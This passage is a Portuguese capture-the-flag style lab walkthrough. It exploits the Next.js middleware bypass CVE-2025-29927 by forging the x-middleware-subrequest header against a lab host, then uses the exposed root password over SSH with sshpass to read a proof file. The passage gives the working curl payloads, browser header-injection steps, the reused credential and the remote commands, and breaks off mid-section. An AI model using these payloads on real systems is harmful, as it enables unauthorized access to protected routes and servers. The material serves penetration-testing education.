---
tags:
  - offsec
  - laboratorio
  - nextjs
  - middleware
  - auth-bypass
  - ssh
alvo: 192.168.134.215
servico: "Next.js HTTP/3000 e OpenSSH/22"
cve: CVE-2025-29927
nivel: iniciante
status: concluido
data: 2026-07-17
hostname: nextjs
---

# Next.js: bypass de middleware até acesso root por SSH

## Como usar este documento

Este walkthrough registra a investigação real, na ordem em que ocorreu. Os comandos foram executados a partir da máquina atacante; quando um comando foi transportado por SSH para o alvo, isso é indicado explicitamente. As saídas mostradas são as que foram obtidas no laboratório. O alvo foi fornecido pelo enunciado como `192.168.134.215`.

## Índice

- [Como pensar](#como-pensar)
- [Conceito da vulnerabilidade](#conceito-da-vulnerabilidade)
- [Pré-requisitos](#pré-requisitos)
- [Preparação — Criar a pasta de evidências](#preparação--criar-a-pasta-de-evidências)
- [Fase 1 — Confirmar alcance](#fase-1--confirmar-alcance)
- [Fase 2 — Enumerar todas as portas TCP](#fase-2--enumerar-todas-as-portas-tcp)
- [Fase 3 — Identificar serviços e a aplicação](#fase-3--identificar-serviços-e-a-aplicação)
- [Fase 4 — Estabelecer o comportamento normal](#fase-4--estabelecer-o-comportamento-normal)
- [Fase 5 — Testar e confirmar o bypass](#fase-5--testar-e-confirmar-o-bypass)
- [Alternativa gráfica — Reproduzir a parte web pelo navegador](#alternativa-gráfica--reproduzir-a-parte-web-pelo-navegador)
- [Fase 6 — Validar as demais rotas e investigar a inconsistência](#fase-6--validar-as-demais-rotas-e-investigar-a-inconsistência)
- [Fase 7 — Usar as credenciais no SSH](#fase-7--usar-as-credenciais-no-ssh)
- [Fase 8 — Descobrir e ler a prova](#fase-8--descobrir-e-ler-a-prova)
- [Fase 9 — Registrar a integridade das evidências](#fase-9--registrar-a-integridade-das-evidências)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Troubleshooting](#troubleshooting)
- [Limpeza e impacto](#limpeza-e-impacto)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria do documento](#auditoria-do-documento)

## Como pensar

```text
IP fornecido pelo lab
        |
        v
Portas 22 e 3000 abertas
        |
        v
HTTP/3000 revela X-Powered-By: Next.js e rotas protegidas
        |
        v
GET /admin sem cabeçalho -> 307 /unauthorized
        |
        v
Pergunta ofensiva: a proteção depende apenas do middleware?
        |
        v
GET /admin + x-middleware-subrequest: middleware -> 200 OK
        |
        v
Credencial root:modeling-katja-lad-common exposta
        |
        v
SSH/22 aceita a credencial -> uid=0(root)
        |
        v
find revela /root/proof.txt -> prova lida
```

O raciocínio central é comparar duas requisições idênticas, mudando somente um cabeçalho. Essa comparação funciona como um experimento controlado: se a resposta muda de redirecionamento para conteúdo administrativo, o cabeçalho é a causa discriminante.

## Conceito da vulnerabilidade

O Next.js permite executar um *middleware* antes de a requisição chegar à página. Uma aplicação pode usar essa camada para perguntar: "este visitante está autenticado e pode abrir `/admin`?". Uma analogia é um porteiro no corredor antes da sala administrativa.

Internamente, o framework usa o cabeçalho `x-middleware-subrequest` para reconhecer subrequisições geradas pelo próprio middleware e impedir recursão. Nas versões vulneráveis, uma requisição externa pode falsificar esse sinal interno. O framework entende que o porteiro já verificou a requisição e pula a checagem. Se a página final não repetir a autorização, o recurso protegido é entregue.

A falha é a [CVE-2025-29927 no advisory oficial do projeto](https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw). O advisory registra como corrigidas as versões `12.3.5`, `13.5.9`, `14.2.25` e `15.2.3`; quando a atualização imediata não é possível, recomenda bloquear requisições externas que contenham esse cabeçalho. A [ficha técnica da vulnerabilidade](https://nvd.nist.gov/vuln/detail/CVE-2025-29927) também classifica o problema como autorização incorreta.

Importante: o cabeçalho não "quebra uma senha". Ele evita que a lógica de autorização seja executada. O impacto posterior depende do que a rota desprotegida expõe; neste lab, ela continha uma credencial reutilizável no SSH.

## Pré-requisitos

| Item | Valor usado | Finalidade |
|---|---|---|
| Máquina atacante | Linux, shell Zsh | Origem de todos os comandos locais |
| IP do alvo | `192.168.134.215` | Valor fornecido pelo enunciado |
| `ping` | utilitário ICMP do sistema | Testar alcance inicial |
| `nmap` | 7.99 | Enumerar portas e serviços |
| `curl` | cliente HTTP do sistema | Comparar respostas e manipular o cabeçalho |
| `ssh` | cliente OpenSSH | Transportar comandos autenticados ao alvo |
| ⚠️ `sshpass` | `/usr/bin/sshpass` | Fornecer a senha no teste automatizado; expõe segredo na linha de comando |
| `find`, `stat`, `cat` | executados no alvo através do SSH | Localizar, inspecionar e ler a prova |
| `mkdir`, `date`, `ip` | utilitários locais do sistema | Criar a pasta e registrar contexto temporal/de rede |
| `sha256sum` | utilitário local do sistema | Registrar hashes das evidências ao final |
| Diretório de evidências | `/root/lab-cve-2025-29927/evidence/` | Preservar os resultados reais |

## Preparação — Criar a pasta de evidências

Todos os arquivos desta investigação foram criados na máquina atacante. Antes da enumeração, o diretório foi criado explicitamente.

**Objetivo:** usar `mkdir` para preparar um caminho local exclusivo para os outputs brutos.

```bash
mkdir -p /root/lab-cve-2025-29927/evidence
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `mkdir` | Cria diretórios na máquina local | Prepara o ciclo de vida das evidências antes de gravá-las |
| `-p` | Cria diretórios-pai ausentes e não falha se já existirem | Permite criar toda a hierarquia de uma vez |
| Caminho absoluto | Define exatamente onde os arquivos ficarão | Evita depender do diretório corrente |

O comando não produziu saída, comportamento normal do `mkdir` em caso de sucesso.

**Objetivo:** registrar com `date` o início da sessão e com `ip` as interfaces locais, sem inferir qual rota seria usada apenas pela lista.

```bash
date -Ins | tee /root/lab-cve-2025-29927/evidence/start-time.txt
ip -brief address | tee /root/lab-cve-2025-29927/evidence/local-ip.txt
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `date -Ins` | Imprime data/hora em formato ISO 8601 com nanossegundos | Ancora temporalmente a coleta |
| Primeiro `| tee` | Exibe e salva o horário | Preserva o contexto temporal |
| `ip -brief address` | Lista interfaces e endereços em formato compacto | Registra o ambiente local real da sessão |
| Segundo `| tee` | Exibe e salva a lista | Mantém a evidência de rede local |

### Saída obtida

```text
2026-07-17T12:36:04,572556208-04:00
lo               UNKNOWN        127.0.0.1/8 ::1/128
eth0             DOWN
wlan0            UP             192.168.15.6/24 2804:7f3:8042:2bdb:3476:a861:1cf7:1441/64 2804:7f3:8042:2bdb:e6aa:eaff:fed5:61a1/64 fe80::e6aa:eaff:fed5:61a1/64
vmnet1           UNKNOWN        192.168.149.1/24 fe80::250:56ff:fec0:1/64
vmnet8           UNKNOWN        192.168.98.1/24 fe80::250:56ff:fec0:8/64
tun0             UNKNOWN        192.168.45.240/24 fe80::ba0e:8eb2:4dd3:b419/64
```

Como nenhum callback foi necessário, nenhum desses endereços locais entrou em payload. A lista foi preservada somente como contexto ambiental; a interface efetivamente escolhida pela tabela de rotas não foi determinada por um comando separado nesta sessão.

## Fase 1 — Confirmar alcance

### Observação, pergunta e hipótese

O IP veio do laboratório, mas ainda não havia evidência de que a VPN/rota alcançava o host. A pergunta era se o alvo responderia antes de iniciar uma varredura mais cara. A hipótese era que respostas ICMP confirmariam alcance e dariam uma noção inicial da latência.

### O que fazer

**Objetivo:** testar rapidamente se o host responde pela rede usando `ping`.

```bash
ping -c 2 -W 2 192.168.134.215 | tee /root/lab-cve-2025-29927/evidence/ping.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ping` | Envia mensagens ICMP Echo Request | Confirma alcance antes da enumeração |
| `-c 2` | Encerra depois de duas tentativas | Produz uma amostra curta e reproduzível |
| `-W 2` | Espera até dois segundos por resposta | Evita espera indefinida em caso de perda |
| `192.168.134.215` | Endereço de destino | IP fornecido pelo lab |
| `|` | Envia a saída do comando anterior ao próximo | Permite exibir e salvar a mesma evidência |
| `tee arquivo` | Mostra a saída e grava uma cópia | Preserva o resultado real para auditoria |

### Saída obtida

```text
64 bytes from 192.168.134.215: icmp_seq=1 ttl=61 time=302 ms
64 bytes from 192.168.134.215: icmp_seq=2 ttl=61 time=323 ms

--- 192.168.134.215 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1000ms
rtt min/avg/max/mdev = 301.538/312.450/323.363/10.912 ms
```

### O que observar / resultado / decisão

As duas respostas e a perda de `0%` confirmaram alcance. O TTL `61` é apenas uma pista de poucos saltos e não prova sozinho um sistema operacional. Com conectividade validada, o próximo teste foi enumerar todas as portas TCP.

## Fase 2 — Enumerar todas as portas TCP

### Observação, pergunta e hipótese

Um laboratório web pode publicar a aplicação fora das portas 80/443. A pergunta ofensiva era quais serviços estavam realmente expostos. A hipótese era que uma varredura das 65.535 portas encontraria tanto o serviço web quanto um possível canal de acesso remoto.

### O que fazer

**Objetivo:** usar `nmap` para descobrir todas as portas TCP abertas, sem presumir portas padrão.

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 192.168.134.215 -oA /root/lab-cve-2025-29927/evidence/nmap-allports
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `nmap` | Realiza descoberta e enumeração de rede | Identifica a superfície TCP exposta |
| `-Pn` | Trata o host como ativo sem depender da descoberta do Nmap | Evita perder o alvo se probes adicionais forem filtrados |
| `-n` | Não faz resolução DNS | Reduz atrasos e mantém o resultado ligado ao IP fornecido |
| `-p-` | Testa todas as portas TCP de 1 a 65535 | Não pressupõe que o web esteja em 80/443 |
| `--min-rate 3000` | Solicita taxa mínima de 3.000 pacotes por segundo | Acelera a descoberta no lab controlado |
| `-T4` | Usa temporização agressiva apropriada a rede estável | Reduz o tempo de enumeração |
| `192.168.134.215` | Define o alvo | IP fornecido pelo enunciado |
| `-oA caminho` | Salva nos formatos normal, XML e grepable | Mantém evidência reutilizável |

### Saída obtida

```text
Nmap scan report for 192.168.134.215
Host is up (0.16s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 44.02 seconds
```

### O que observar / resultado / decisão

Somente `22/tcp` e `3000/tcp` estavam abertos. O rótulo inicial `ppp` na porta 3000 veio da tabela de portas do scanner e ainda não identificava a aplicação. Como havia SSH e uma porta alta, o teste seguinte buscou versões e respostas de aplicação especificamente nessas duas portas.

## Fase 3 — Identificar serviços e a aplicação

### O que fazer

**Objetivo:** aprofundar o `nmap` somente nas portas descobertas, executando scripts padrão e detecção de versão.

```bash
nmap -Pn -n -sC -sV -p22,3000 192.168.134.215 -oA /root/lab-cve-2025-29927/evidence/nmap-services | tee /root/lab-cve-2025-29927/evidence/nmap-services-console.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Pula a descoberta prévia | O alcance já havia sido confirmado |
| `-n` | Desativa DNS | Evita ruído e atraso |
| `-sC` | Executa o conjunto padrão de scripts NSE | Coleta banners e chaves públicas com baixo impacto |
| `-sV` | Faz sondagem de versão | Diferencia o serviço real do rótulo por porta |
| `-p22,3000` | Limita às portas já descobertas | Torna a sondagem profunda objetiva |
| `-oA caminho` | Salva três formatos de resultado | Preserva a evidência completa |
| `| tee arquivo` | Exibe e salva a saída de console | Facilita a consulta do resultado bruto |

### Saída obtida

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 f2:5a:a9:66:65:3e:d0:b8:9d:a5:16:8c:e8:16:37:e2 (ECDSA)
|_  256 9b:2d:1d:f8:13:74:ce:96:82:4e:19:35:f9:7e:1b:68 (ED25519)
3000/tcp open  ppp?
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     X-Powered-By: Next.js
|     Content-Type: text/html; charset=utf-8
```

(saída truncada — a real é maior; o arquivo de evidência contém o fingerprint HTTP integral.)

### O que observar / resultado / decisão

O cabeçalho `X-Powered-By: Next.js` resolveu a ambiguidade da porta 3000. A presença simultânea de OpenSSH sugeria que credenciais eventualmente expostas pela aplicação deveriam ser testadas nesse serviço. Antes de formular o payload, porém, era necessário observar as rotas publicadas e medir o bloqueio normal.

## Fase 4 — Estabelecer o comportamento normal

### 4.1 Página pública e rotas anunciadas

**Objetivo:** usar `curl` como cliente HTTP transparente, preservando cabeçalhos e corpo da resposta inicial.

```bash
curl -iS --max-time 15 http://192.168.134.215:3000/ | tee /root/lab-cve-2025-29927/evidence/curl-root.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Envia uma requisição HTTP | Permite controlar e comparar cabeçalhos |
| `-i` | Inclui cabeçalhos da resposta no output | Torna visíveis status e fingerprint |
| `-S` | Mostra erro mesmo quando a saída silenciosa for usada | Facilita diagnóstico; aqui preserva mensagens de erro |
| `--max-time 15` | Limita toda a operação a 15 segundos | Evita travamento em conexão lenta |
| URL terminada em `/` | Solicita a página inicial | Descobre links expostos pela própria aplicação |
| `| tee arquivo` | Exibe e grava a resposta | Preserva o HTML bruto |

### Saída obtida

```http
HTTP/1.1 200 OK
X-Powered-By: Next.js
Content-Type: text/html; charset=utf-8
Content-Length: 2384

<h1 class="text-3xl font-bold text-center text-gray-800 mb-4">Next.js Middleware Bypass Test App</h1>
<a href="/dashboard">
<a href="/admin">
<a href="/profile">
<a href="/api/secret">
```

(saída truncada — a real é maior; foram preservados os campos que identificaram a tecnologia e as quatro rotas.)

### O que observar

A rota raiz não exigia autenticação e anunciava explicitamente quatro caminhos "protegidos". Isso elimina a necessidade de inventar nomes ou executar enumeração de diretórios: os endpoints vieram do HTML real.

### 4.2 Baseline de `/admin`

**Objetivo:** medir com `curl` a resposta normal da rota administrativa, sem o cabeçalho de bypass.

```bash
curl -iS --max-time 15 http://192.168.134.215:3000/admin | tee /root/lab-cve-2025-29927/evidence/curl-admin-baseline.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-iS --max-time 15` | Mantém cabeçalhos, erros e limite de tempo | Usa as mesmas condições da requisição anterior |
| `/admin` | Seleciona a rota anunciada como administrativa | Cria o controle negativo do experimento |
| `| tee arquivo` | Exibe e preserva a resposta | Permite comparação posterior |

### Saída obtida

```http
HTTP/1.1 307 Temporary Redirect
location: /unauthorized
Transfer-Encoding: chunked

/unauthorized
```

### O que observar / hipótese / decisão

O status `307` e `location: /unauthorized` mostraram que uma camada interceptava o acesso antes de entregar `/admin`. Junto do fingerprint Next.js e do objetivo do lab, isso sustentou a hipótese de autorização implementada exclusivamente em middleware. O teste discriminante seria repetir a requisição acrescentando somente `x-middleware-subrequest`.

## Fase 5 — Testar e confirmar o bypass

### Como o payload funciona

O cliente envia um cabeçalho HTTP chamado `x-middleware-subrequest` com o valor `middleware`. O servidor Next.js, e não o shell local, interpreta esse par nome/valor. Nesta instância, um único segmento `middleware` foi suficiente para fazer o framework pular a verificação.

### O que fazer

**Objetivo:** usar a opção de cabeçalho do `curl` para mudar uma única variável em relação ao baseline.

```bash
curl -iS --max-time 15 -H "x-middleware-subrequest: middleware" http://192.168.134.215:3000/admin | tee /root/lab-cve-2025-29927/evidence/curl-admin-middleware.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-iS --max-time 15` | Preserva as condições do baseline | Faz uma comparação controlada |
| `-H "nome: valor"` | Adiciona um cabeçalho HTTP | Injeta o marcador interno que o framework vulnerável confia |
| Aspas duplas | Mantêm o cabeçalho inteiro como um argumento | O espaço depois dos dois-pontos não vira separador do shell |
| `x-middleware-subrequest` | Nome do cabeçalho interno | Aciona a condição vulnerável |
| `middleware` | Valor que identifica a cadeia do middleware neste app | Foi o payload testado nesta instância |
| `/admin` | Mantém exatamente a rota do baseline | Isola o cabeçalho como única mudança |
| `| tee arquivo` | Mostra e preserva a resposta | Guarda a prova da mudança de status e do segredo |

### Saída obtida

```http
HTTP/1.1 200 OK
X-Powered-By: Next.js
Content-Type: text/html; charset=utf-8
Content-Length: 1707

<h1 class="text-2xl font-bold text-gray-800">Admin Panel</h1>
<p class="text-gray-600 mt-2">This is an admin-only section.</p>
<p class="text-red-500 font-bold mt-4">root:modeling-katja-lad-common</p>
```

(saída truncada — a real é maior; o HTML completo foi salvo na evidência.)

### O que observar / resultado / decisão

A mesma URL passou de `307` para `200`, e o corpo agora dizia `Admin Panel`. Como o cabeçalho foi a única mudança, o resultado confirmou o bypass. O conteúdo revelou o par `root:modeling-katja-lad-common`; como a porta 22 já havia sido identificada como SSH, o próximo passo útil seria testar exatamente esse par no serviço remoto.

Também foi testado o valor repetido cinco vezes:

```bash
curl -iS --max-time 15 -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" http://192.168.134.215:3000/admin | tee /root/lab-cve-2025-29927/evidence/curl-admin-middleware_middleware_middleware_middleware_middleware.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `middleware:` repetido | Simula uma cadeia interna mais profunda | Verifica uma variante conhecida do mesmo mecanismo |
| Demais elementos | Iguais ao teste anterior | Mantém rota, cliente e coleta constantes |

O resultado também foi `HTTP/1.1 200 OK` com a mesma credencial. Contudo, a repetição não era necessária neste alvo porque o valor simples já havia funcionado.

## Alternativa gráfica — Reproduzir a parte web pelo navegador

> **Não executado nesta máquina — alternativa didática**

Esta seção ensina como uma pessoa com interface gráfica pode chegar ao mesmo resultado da exploração web sem usar o terminal. Não há screenshot nem saída atribuída a este procedimento, pois a exploração real foi feita com `curl`. Os valores esperados abaixo são pontos de comparação derivados das respostas HTTP reais já documentadas nas Fases 4 e 5, não uma nova execução.

### Mapa mental da operação gráfica

```text
Navegador abre /admin normalmente
              |
              v
DevTools registra o redirecionamento para /unauthorized
              |
              v
Editar e reenviar a requisição original para /admin
              |
              v
Adicionar x-middleware-subrequest: middleware
              |
              v
Inspecionar a resposta HTTP no painel Response/Resposta
              |
              v
Procurar Admin Panel e a credencial no HTML retornado
```

### Opção A — Firefox com DevTools, sem instalar extensão

Esta é a opção mais direta quando o Firefox oferece **Editar e reenviar** no Monitor de Rede. Ela mostra o resultado no painel de resposta das ferramentas de desenvolvedor; não necessariamente renderiza o painel administrativo na aba principal.

1. Abra o navegador e visite `http://192.168.134.215:3000/`.
2. Confirme visualmente que a página inicial mostra **Next.js Middleware Bypass Test App** e links para **Dashboard**, **Admin Panel** e **Profile**.
3. Abra as ferramentas de desenvolvedor com `F12` ou pelo menu **Ferramentas do navegador → Ferramentas de desenvolvimento Web**.
4. Selecione a aba **Rede** ou **Network**. Ative **Persistir registros/Persist Logs**, se disponível, para que a requisição original não desapareça depois do redirecionamento.
5. Na barra de endereços, abra `http://192.168.134.215:3000/admin`.
6. A aba será enviada para `/unauthorized`. No painel de rede, procure a requisição cujo caminho original é `/admin`, e não a requisição posterior para `/unauthorized`.
7. Clique com o botão direito na linha de `/admin` e escolha **Editar e reenviar/Edit and Resend**.
8. Confira os campos antes de alterar qualquer coisa:

| Campo gráfico | Valor | Por que conferir |
|---|---|---|
| Método | `GET` | Mantém o mesmo método do baseline |
| URL | `http://192.168.134.215:3000/admin` | Evita reenviar acidentalmente `/unauthorized` |
| Corpo | vazio | A rota é acessada por GET, sem dados de formulário |

9. Na área de cabeçalhos da requisição, adicione exatamente:

```http
x-middleware-subrequest: middleware
```

| Elemento | O que significa | Erro comum |
|---|---|---|
| `x-middleware-subrequest` | Nome do cabeçalho interpretado pelo Next.js | Colocar o texto na URL ou no corpo da requisição |
| `:` | Separa nome e valor na representação HTTP | Omitir o separador ao usar um editor de cabeçalhos em texto |
| `middleware` | Valor que funcionou nesta instância | Adicionar aspas literais em volta do valor |

10. Clique em **Enviar/Send**.
11. Selecione a nova requisição no painel de rede e abra **Resposta/Response**.
12. Compare com o baseline. O indício de sucesso não é apenas "alguma resposta": procure status `200`, o texto `Admin Panel` e a linha da credencial que a resposta real da Fase 5 revelou.

### Opção B — Renderizar a página na aba com um modificador de cabeçalhos

> **Não executado nesta máquina — alternativa didática**

Se o objetivo for ver o painel administrativo renderizado na aba, e não apenas ler o HTML no DevTools, pode-se usar uma extensão gráfica de modificação de cabeçalhos que esteja disponível na loja oficial do navegador. A interface exata varia entre extensões; o princípio é criar uma regra limitada ao host do laboratório.

1. Instale uma extensão de modificação de cabeçalhos a partir da loja oficial do navegador e revise as permissões solicitadas.
2. Crie uma regra de **Request Header/Cabeçalho de requisição**.
3. Restrinja a regra ao endereço `http://192.168.134.215:3000/` ou, se a interface permitir, somente ao caminho `/admin`.
4. Preencha os campos gráficos assim:

| Campo | Valor exato |
|---|---|
| Nome/Header name | `x-middleware-subrequest` |
| Valor/Header value | `middleware` |
| Estado | habilitado somente durante o teste |

5. Com a regra ativa, abra uma nova navegação para `http://192.168.134.215:3000/admin` ou recarregue a página ignorando o cache.
6. Use o painel **Network/Rede** para confirmar que o cabeçalho realmente saiu na requisição. Não conclua sucesso apenas porque a extensão mostra a regra como ativa.
7. Compare o comportamento com a navegação sem a regra: o controle negativo redireciona para `/unauthorized`; a requisição manipulada deve entregar o conteúdo administrativo.
8. Ao terminar, desative ou remova a regra. Isso evita enviar um cabeçalho interno de framework a outros sites ou a futuras requisições por engano.

### Como saber se realmente funcionou

| Evidência | Falha/baseline | Bypass bem-sucedido neste lab |
|---|---|---|
| URL solicitada | `/admin` | `/admin` |
| Cabeçalho manipulado | ausente | `x-middleware-subrequest: middleware` |
| Status HTTP | `307 Temporary Redirect` | `200 OK` |
| Cabeçalho `Location` | `/unauthorized` | ausente na resposta bem-sucedida |
| Conteúdo | redirecionamento/negação | `Admin Panel` e a credencial no HTML |

### Erros comuns na interface gráfica

- Editar a requisição de `/unauthorized` em vez da requisição original de `/admin`.
- Adicionar o cabeçalho em **Response Headers**. O valor precisa estar nos **Request Headers**, pois ele deve viajar do navegador para o servidor.
- Digitar `"middleware"` com aspas literais. O valor é somente `middleware`.
- Seguir o redirecionamento automaticamente e olhar apenas a última linha do painel de rede. O status importante é o da requisição original.
- Deixar a regra global ativa depois do teste.
- Confundir o painel **Preview/Prévia** vazio com falha. Confirme também as abas **Headers/Cabeçalhos** e **Response/Resposta**.

## Fase 6 — Validar as demais rotas e investigar a inconsistência

### Rotas de página

**Objetivo:** verificar com `curl` se o mesmo bypass se aplica às outras páginas anunciadas.

```bash
for route in dashboard profile api/secret; do
  safe=$(printf '%s' "$route" | tr '/' '_')
  curl -iS --max-time 15 -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' "http://192.168.134.215:3000/$route" | tee "/root/lab-cve-2025-29927/evidence/curl-bypass-${safe}.txt"
done
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `for route in dashboard profile api/secret; do` e `done` | Repete o bloco para cada rota literal | Testa as três rotas restantes de modo consistente |
| `;` | Separa partes da estrutura do shell | Delimita lista, início e fim do laço |
| `safe=$(printf '%s' "$route" \| tr '/' '_')` | Executa o comando interno e guarda o resultado | Converte a barra da rota API em nome de arquivo seguro |
| `printf '%s' "$route"` | Imprime o valor sem adicionar formatação extra | Entrega o nome exato ao próximo comando |
| Primeiro `|` | Envia o nome da rota ao `tr` | Forma o nome da evidência |
| `tr '/' '_'` | Troca barra por sublinhado | Evita criar subdiretório acidental no nome do arquivo |
| `$route` e `${safe}` | Expansões feitas pelo shell local | Inserem cada rota e seu nome sanitizado |
| Aspas simples no cabeçalho | Mantêm o valor totalmente literal | Não há variável para expandir ali |
| Aspas duplas na URL/caminho | Permitem expansão das variáveis sem separar palavras | Montam cada URL e arquivo |
| Segundo `| tee` | Salva uma resposta por rota | Preserva os três resultados |

### Saídas obtidas

```text
/dashboard -> HTTP/1.1 200 OK -> Dashboard
/profile   -> HTTP/1.1 200 OK -> User Profile
/api/secret -> HTTP/1.1 404 Not Found
```

As duas páginas confirmaram que o bypass não estava limitado a `/admin`. A rota `/api/secret`, entretanto, retornou `404`, apesar de aparecer no HTML inicial.

### Teste de controle da rota inconsistente

**Objetivo:** remover o cabeçalho e verificar se o `404` da API era causado pelo payload ou pela ausência da rota.

```bash
curl -iS --max-time 15 http://192.168.134.215:3000/api/secret | tee /root/lab-cve-2025-29927/evidence/curl-api-secret-baseline.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-iS --max-time 15` | Mostra status/cabeçalhos e limita o tempo | Mantém o método de coleta |
| `/api/secret` | Seleciona a rota divergente | Testa o caminho sem o cabeçalho |
| Ausência de `-H` | Remove a variável do bypass | Distingue falha do payload de rota inexistente |
| `| tee arquivo` | Exibe e preserva o controle | Documenta o troubleshooting real |

### Saída obtida

```http
HTTP/1.1 404 Not Found
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
X-Powered-By: Next.js
Content-Type: text/html; charset=utf-8

<title>404: This page could not be found</title>
```

(saída truncada — a real é maior; o HTML completo foi preservado.)

### Resultado e decisão

O mesmo `404` com e sem o cabeçalho mostrou que a inconsistência pertencia à aplicação: o link existia no frontend, mas não havia handler acessível nesse caminho. Isso não invalidou o bypass confirmado nas três páginas, nem bloqueou a cadeia, porque `/admin` já havia fornecido a credencial.

## Fase 7 — Usar as credenciais no SSH

### Fluxo de interpretação

```text
shell atacante
  -> sshpass fornece a senha ao cliente ssh local
  -> ssh autentica em 192.168.134.215:22 como root
  -> o shell remoto interpreta a string entre aspas simples
  -> stdout remoto volta pelo canal SSH e tee salva localmente
```

> ⚠️ A senha aparece em texto claro na linha de comando do `sshpass` e pode ficar visível no histórico ou na lista de processos. Isto foi aceitável somente no laboratório descartável; em ambiente real, use chaves ou entrada interativa.

**Payload executado no alvo — não executar isoladamente no atacante:** a sequência de `id` até `find /root /home` aparece integralmente dentro das aspas simples no comando abaixo. Esse é o transporte realmente usado.

**Objetivo:** autenticar com `sshpass` + `ssh`, confirmar a identidade remota e descobrir arquivos de prova sem modificar o alvo.

```bash
sshpass -p 'modeling-katja-lad-common' ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 root@192.168.134.215 'id; hostname; pwd; uname -a; printf "\nCandidate proof files:\n"; find /root /home -maxdepth 3 -type f \( -iname "*flag*" -o -iname "proof.txt" -o -iname "local.txt" \) -print 2>/dev/null' | tee /root/lab-cve-2025-29927/evidence/ssh-validation.txt
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass` | Automatiza a entrega de senha ao SSH | Valida exatamente a credencial exposta |
| `-p 'senha'` | Define a senha literal | Usa o segredo obtido na fase anterior |
| `ssh` | Abre o canal remoto criptografado | Testa o serviço descoberto na porta 22 |
| `-o StrictHostKeyChecking=accept-new` | Aceita uma chave nunca vista, mas rejeita mudança posterior | Permite a primeira conexão mantendo proteção contra troca de chave |
| `-o ConnectTimeout=10` | Limita o estabelecimento da conexão a 10 segundos | Evita espera indefinida |
| `root@192.168.134.215` | Define usuário e host remotos | Usa o par revelado pelo painel e o IP do lab |
| Aspas simples externas | Faz o shell local enviar o payload como uma única string | Garante que os comandos sejam interpretados no alvo |
| `;` | Executa os comandos remotos em sequência | Coleta identidade, host, diretório, kernel e arquivos no mesmo canal |
| `printf "\nCandidate proof files:\n"` | Imprime um separador com quebras de linha | Torna a saída legível; as aspas escapadas pertencem à string remota |
| `find /root /home` | Procura nos diretórios de usuário do alvo | Busca provas em escopo restrito, sem varrer todo o sistema |
| `-maxdepth 3` | Limita a profundidade | Reduz custo e ruído |
| `-type f` | Aceita somente arquivos | Exclui diretórios com nomes parecidos |
| `\(` e `\)` | Agrupam os testes; a barra preserva os parênteses para o `find` | Permite combinar três nomes alternativos |
| `-iname` | Compara nome sem diferenciar maiúsculas/minúsculas | Encontra variações comuns de flags |
| `"*flag*"` | Curinga interpretado pelo `find`, não pelo shell | Casa qualquer arquivo com `flag` no nome |
| `-o` dentro do `find` | Representa OU lógico | Aceita qualquer um dos três padrões |
| `2>/dev/null` | Descarta apenas erros do processo remoto | Evita ruído de caminhos sem permissão |
| `| tee arquivo` fora das aspas | É interpretado localmente e salva a saída recebida | Preserva a evidência na máquina atacante |

### Saída obtida

```text
Warning: Permanently added '192.168.134.215' (ED25519) to the list of known hosts.
uid=0(root) gid=0(root) groups=0(root)
nextjs
/root
Linux nextjs 6.8.0-58-generic #60-Ubuntu SMP PREEMPT_DYNAMIC Fri Mar 14 18:29:48 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux

Candidate proof files:
/root/proof.txt
```

### O que observar / resultado / decisão

`uid=0(root)` comprovou acesso com o nível máximo de privilégio; não houve etapa separada de escalação. O hostname real era `nextjs`. O `find` revelou `/root/proof.txt` antes de qualquer tentativa de leitura, satisfazendo a ordem descoberta → inspeção → leitura.

## Fase 8 — Descobrir e ler a prova

O caminho `/root/proof.txt` veio da saída da Fase 7. O comando seguinte primeiro inspecionou metadados com `stat` e depois leu o arquivo.

> ⚠️ A mesma ressalva de senha em linha de comando se aplica ao `sshpass` abaixo.

**Payload executado no alvo — não executar isoladamente no atacante:** `stat -c "%A %U:%G %s bytes %n" /root/proof.txt; printf "proof: "; cat /root/proof.txt`. O transporte completo é o SSH mostrado abaixo.

**Objetivo:** usar `ssh` para comprovar a existência/permissões da prova e retornar seu conteúdo pelo canal autenticado.

```bash
sshpass -p 'modeling-katja-lad-common' ssh -o StrictHostKeyChecking=yes -o ConnectTimeout=10 root@192.168.134.215 'stat -c "%A %U:%G %s bytes %n" /root/proof.txt; printf "proof: "; cat /root/proof.txt' | tee /root/lab-cve-2025-29927/evidence/proof.txt
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass -p` | Fornece a senha descoberta | Repete a autenticação já validada |
| `StrictHostKeyChecking=yes` | Exige a chave já registrada | A primeira conexão criou o vínculo; agora não se aceita chave nova |
